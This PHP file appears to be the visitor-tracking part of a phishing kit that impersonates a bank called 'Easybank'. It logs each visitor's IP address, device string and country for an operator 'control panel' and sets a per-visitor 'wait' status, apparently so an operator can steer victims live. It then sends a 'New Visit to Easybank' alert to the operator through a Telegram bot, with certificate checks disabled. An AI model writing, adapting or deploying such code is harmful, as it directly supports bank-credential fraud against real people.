<?php
include 'config.php';

function get_client_ip() {
    $ip = $_SERVER['REMOTE_ADDR'];
    if (isset($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    }
    return trim($ip);
}

$ip = get_client_ip();
$user_agent = $_SERVER['HTTP_USER_AGENT'];

function get_ip_country_code($ip) {
    $url = "http://ip-api.com/json/" . $ip . "?fields=countryCode";
    if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) === false) {
        $url = "http://ip-api.com/json/?fields=countryCode";
    }
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 3);
    $response = curl_exec($ch);
    curl_close($ch);
    $data = json_decode($response, true);
    return $data['countryCode'] ?? '';
}

function get_flag_emoji($code) {
    if (empty($code)) return '';
    $code = strtoupper($code);
    if (!function_exists('mb_chr')) return $code;
    return mb_chr(127397 + ord($code[0])) . mb_chr(127397 + ord($code[1]));
}

$country_code = get_ip_country_code($ip);
$flag = get_flag_emoji($country_code);

// Tracking for control panel
$data_dir = __DIR__ . '/data';
if (!file_exists($data_dir)) mkdir($data_dir, 0777, true);
$user_file = $data_dir . '/user_' . md5($ip) . '.json';
$user_data = [
    'ip' => $ip,
    'last_seen' => time(),
    'user_agent' => $user_agent,
    'country' => $country_code,
    'flag' => $flag
];
file_put_contents($user_file, json_encode($user_data));

// Set initial status to 'wait' if not already set
$status_file = $data_dir . '/status_' . md5($ip) . '.txt';
if (!file_exists($status_file)) {
    file_put_contents($status_file, 'wait');
}

$message = "👀 **New Visit to Easybank**\n";
$message .= "🌍 **IP:** " . $ip . " " . $flag . "\n";
$message .= "📱 **Device:** " . $user_agent . "\n";

if (!empty($visitBotToken) && !empty($visitChatId)) {
    $url = "https://api.telegram.org/bot" . $visitBotToken . "/sendMessage";
    $data = [
        'chat_id' => $visitChatId,
        'text' => $message,
        'parse_mode' => 'Markdown'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 1); 
    $response = curl_exec($ch);
    curl_close($ch);
}
?>